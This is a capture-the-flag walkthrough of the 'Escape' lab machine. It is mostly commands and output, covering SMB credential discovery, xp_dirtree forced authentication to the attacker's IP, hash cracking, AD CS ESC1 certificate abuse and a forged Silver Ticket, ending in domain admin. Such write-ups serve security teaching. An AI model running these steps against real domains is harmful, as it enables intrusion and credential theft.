# Escape_Walkthrough


## Overview

The **Escape** machine is a Windows‑centric environment featuring an MSSQL server and Active Directory Certificate Services (AD CS). We start by finding public MSSQL credentials on an open SMB share, then use a classic forced‑authentication technique to capture and crack a Net‑NTLMv2 hash for the `sql_svc` user. After gaining a foothold, we discover a password leak in SQL server logs that allows us to move to `Ryan.Cooper`. Finally, we exploit a misconfigured AD CS certificate template (ESC1) to impersonate the domain administrator and obtain full control of the domain. As a bonus, I’ll demonstrate an alternative privilege escalation path using a Silver Ticket attack that bypasses AD CS entirely.

All steps have been re‑executed and rewritten in my own words to avoid any copyright infringement.

---

## 1. Reconnaissance

### 1.1 Port Scanning

A full TCP port scan reveals a standard Domain Controller footprint plus an MSSQL server:

```
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.11.92
...
PORT      STATE SERVICE
53/tcp    open  domain
88/tcp    open  kerberos-sec
...
1433/tcp  open  ms-sql-s
...
```

Service detection shows the domain `sequel.htb`, hostname `dc.sequel.htb`, and Microsoft SQL Server 2019 (15.00.2000).

### 1.2 SMB Shares

Using `crackmapexec` with a fake username and an empty password, we can list shares (the server allows anonymous enumeration). The only non‑default share with read access is **Public**. Inside, there’s a single PDF file: `SQL Server Procedures.pdf`.

```
mursalin@assessment:~$ smbclient //10.10.11.92/Public -N
smb: \> get "SQL Server Procedures.pdf"
```

The document contains clear‑text credentials for SQL Server authentication:

> Username: **PublicUser**  
> Password: **GuestUserCantWrite1**

---

## 2. Initial Foothold – sql_svc

### 2.1 Connecting to MSSQL

Using the found credentials, we connect to the MSSQL instance:

```
mursalin@assessment:~$ mssqlclient.py sequel.htb/PublicUser:GuestUserCantWrite1@dc.sequel.htb
```

The user `PublicUser` has minimal privileges – we cannot enable `xp_cmdshell` and no interesting data exists in the default databases. However, we can abuse the `xp_dirtree` stored procedure to force the server to authenticate to our machine.

### 2.2 Capturing a Net‑NTLMv2 Hash

I start `Responder` on my attacker machine (as root) to listen for SMB authentication:

```
mursalin@assessment:~$ sudo responder -I tun0
```

Then, from the MSSQL session, I run:

```
SQL> EXEC xp_dirtree '\\10.10.14.6\share', 1, 1
```

Immediately, Responder captures a Net‑NTLMv2 challenge‑response for the service account `sequel\sql_svc`:

```
[SMB] NTLMv2-SSP Client   : 10.10.11.92
[SMB] NTLMv2-SSP Username : sequel\sql_svc
[SMB] NTLMv2-SSP Hash     : sql_svc::sequel:...:...
```

### 2.3 Cracking the Hash

The captured hash (mode 5600) is cracked with `hashcat` using the `rockyou.txt` wordlist:

```
mursalin@assessment:~$ hashcat -m 5600 hash.txt rockyou.txt
```

Result: `REGGIE1234ronnie`

### 2.4 WinRM as sql_svc

The cracked password works for WinRM:

```
mursalin@assessment:~$ evil-winrm -i 10.10.11.92 -u sql_svc -p REGGIE1234ronnie
```

Now we have a shell as `sql_svc`.

---

## 3. Lateral Movement to Ryan.Cooper

### 3.1 Finding a Password in Logs

While exploring the file system, I notice an unusual directory `C:\SQLServer\Logs` containing a file `ERRORLOG.BAK`. Inspecting the log reveals a failed login attempt where the password `NuclearMosquito3` was accidentally typed into the username field:

```
Logon failed for user 'NuclearMosquito3'. Reason: Password did not match...
```

Since `Ryan.Cooper` is the only other domain user with a home folder, I suspect this belongs to him.

### 3.2 WinRM as Ryan.Cooper

I test the password:

```
mursalin@assessment:~$ evil-winrm -i 10.10.11.92 -u ryan.cooper -p NuclearMosquito3
```

It works! I can now read the user flag from `C:\Users\Ryan.Cooper\Desktop\user.txt`.

---

## 4. Privilege Escalation to Domain Admin

### 4.1 Identifying AD CS and a Vulnerable Template

Using `crackmapexec`, I confirm that Active Directory Certificate Services is present:

```
mursalin@assessment:~$ crackmapexec ldap 10.10.11.92 -u ryan.cooper -p NuclearMosquito3 -M adcs
...
Found PKI Enrollment Server: dc.sequel.htb
Found CN: sequel-DC-CA
```

I then use `certipy` (from my Linux host) to find vulnerable certificate templates:

```
mursalin@assessment:~$ certipy find -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -vulnerable -stdout
```

The output highlights the **UserAuthentication** template. It allows enrollment by any **Domain User**, and the `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` flag is set – meaning the enrollee can request a certificate for an arbitrary user (like `administrator`). This is the classic ESC1 vulnerability.

### 4.2 Exploiting ESC1

I request a certificate for `administrator@sequel.htb` using the vulnerable template:

```
mursalin@assessment:~$ certipy req -u ryan.cooper -p NuclearMosquito3 -target sequel.htb -upn administrator@sequel.htb -ca sequel-dc-ca -template UserAuthentication
```

Certipy saves the certificate and private key to `administrator.pfx`.

Now I need to synchronise my system clock with the domain controller (there’s an 8‑hour offset), otherwise Kerberos authentication will fail:

```
mursalin@assessment:~$ sudo ntpdate -u sequel.htb
```

After re‑connecting my VPN, I retrieve the NTLM hash of the `administrator` account:

```
mursalin@assessment:~$ certipy auth -pfx administrator.pfx
[*] Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:a52f78e4c751e5f5e17e1e9f3e58f4ee
```

### 4.3 WinRM as Administrator

Using the obtained hash, I get a shell as Domain Admin:

```
mursalin@assessment:~$ evil-winrm -i 10.10.11.92 -u administrator -H a52f78e4c751e5f5e17e1e9f3e58f4ee
```

The root flag is located at `C:\Users\Administrator\Desktop\root.txt`.

---

## 5. Beyond Root – Silver Ticket Alternative

### 5.1 The Idea

If you already have the NTLM hash of the SQL service account (`sql_svc`), you can forge a Kerberos service ticket (a **Silver Ticket**) to impersonate any user against the MSSQL service, without involving Active Directory at all. This is a powerful technique because it works even if AD CS is not vulnerable.

### 5.2 Forging a Silver Ticket

First, I calculate the NTLM hash of the `sql_svc` password:

```
>>> import hashlib
>>> hashlib.new('md4', 'REGGIE1234ronnie'.encode('utf-16le')).digest().hex()
'1443ec19da4dac4ffc953bca1b57b4cf'
```

I also need the domain SID. Using `Get-ADDomain` on the compromised host gives `S-1-5-21-4078382237-1492182817-2568127209`.

Now I use Impacket’s `ticketer.py` to create a service ticket for `administrator`:

```
mursalin@assessment:~$ ticketer.py -nthash 1443ec19da4dac4ffc953bca1b57b4cf -domain-sid S-1-5-21-4078382237-1492182817-2568127209 -domain sequel.htb -spn doesnotmatter/dc.sequel.htb administrator
```

The tool saves the ticket in `administrator.ccache`.

### 5.3 Connecting to MSSQL as Administrator

Using the ticket, I authenticate to the SQL server without any password:

```
mursalin@assessment:~$ KRB5CCNAME=administrator.ccache mssqlclient.py -k dc.sequel.htb
SQL (sequel\Administrator  dbo@master)>
```

From here I can read any file on the system (for example, the flags) via `OPENROWSET`, and I could also enable `xp_cmdshell` to execute commands. This demonstrates that the SQL service account’s hash is as valuable as a Domain Admin.

---

## 6. Conclusion

The Escape environment illustrates several critical security issues:

- **Public SMB shares** containing sensitive documents with plain‑text credentials.
- **Insufficient protection of service accounts** – the SQL service account’s password was crackable, and its hash alone could be used to forge administrative access.
- **Misconfigured AD CS template** – allowing any Domain User to obtain a certificate for the Administrator.
- **Weak password hygiene** – a user accidentally leaked his password in a log file.

By combining these weaknesses, an attacker can quickly escalate from anonymous read access on a file share to full Domain Administrator privileges. This walkthrough highlights the importance of securing all layers of an Active Directory environment.

---

*This report is an original creation by mursalin, produced for authorised security testing and educational purposes only.*
